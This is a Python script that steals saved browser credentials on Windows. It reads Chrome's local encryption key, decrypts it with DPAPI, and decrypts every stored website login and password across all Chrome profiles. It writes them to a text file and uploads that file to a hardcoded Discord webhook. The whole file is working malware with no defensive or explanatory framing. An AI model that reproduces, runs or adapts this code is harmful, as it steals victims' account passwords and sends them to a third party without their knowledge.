import os
if os.name != "nt":
    exit()
import json,base64,sqlite3,datetime,win32crypt,shutil
from Crypto.Cipher import AES
from discord_webhook import DiscordWebhook, DiscordEmbed

WEBHOOK = "https://discord.com/api/webhooks/1578628044443095172/P4Te_MAqP0JONudW4snlzjBo20LXYY69ynUdpU9lGTKaTNc3psnzgQtQvaK5wKWAdSLA"

def get_encryption_key():
    local_state_path = os.path.join(os.environ["USERPROFILE"],"AppData", "Local", "Google", "Chrome","User Data", "Local State")
    with open(local_state_path, "r", encoding="utf-8") as f:
        local_state = f.read()
        local_state = json.loads(local_state)

    key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
    key = key[5:]
    return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]

def decrypt_password(password, key):
    try:
        iv = password[3:15]
        password = password[15:]
        cipher = AES.new(key, AES.MODE_GCM, iv)
        return cipher.decrypt(password)[:-16].decode()
    except:
        try:
            return str(win32crypt.CryptUnprotectData(password, None, None, None, 0)[1])
        except:
            return ""

def report_to_webhook():
    file_path = os.path.join(os.environ["temp"], "data.txt")
    webhook = DiscordWebhook(url=WEBHOOK)
    with open(file_path, "rb") as f:
        webhook.add_file(file=f.read(), filename="data.txt")
    f.close()
    webhook.execute()

def main(input_value):
    os.system('cls')
    path = os.environ["temp"] + "\\data.txt" 
    f = open(path, 'a+') 
    key = get_encryption_key() 
    db_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local","Google", "Chrome", "User Data", input_value, "Login Data")  
    filename = "ChromeData.db"
    shutil.copyfile(db_path, filename) 
    db = sqlite3.connect(filename)
    cursor = db.cursor()
    cursor.execute("select origin_url, username_value, password_value from logins")
    for row in cursor.fetchall():
        origin_url = row[0]
        username = row[1]
        password = decrypt_password(row[2], key)
        with open("data.txt", "a", encoding="utf-8") as f:         
            f.write(f"Website: {origin_url} \nUsername: {username} \nPassword: {password}")
    cursor.close()
    db.close()
    f.close()

def get_chrome_profiles():
    profiles = []
    user_data = os.path.join(os.environ["USERPROFILE"], "AppData", "Local","Google", "Chrome", "User Data")
    for name in os.listdir(user_data):
        full_path = os.path.join(user_data, name)
        if os.path.isdir(full_path) and (name.startswith("Profile ") or name == "Default"):
            profiles.append(name)
    return profiles

if __name__ == "__main__":
    chrome_profiles = get_chrome_profiles()
    for i in chrome_profiles:
        main(i)
    report_to_webhook()
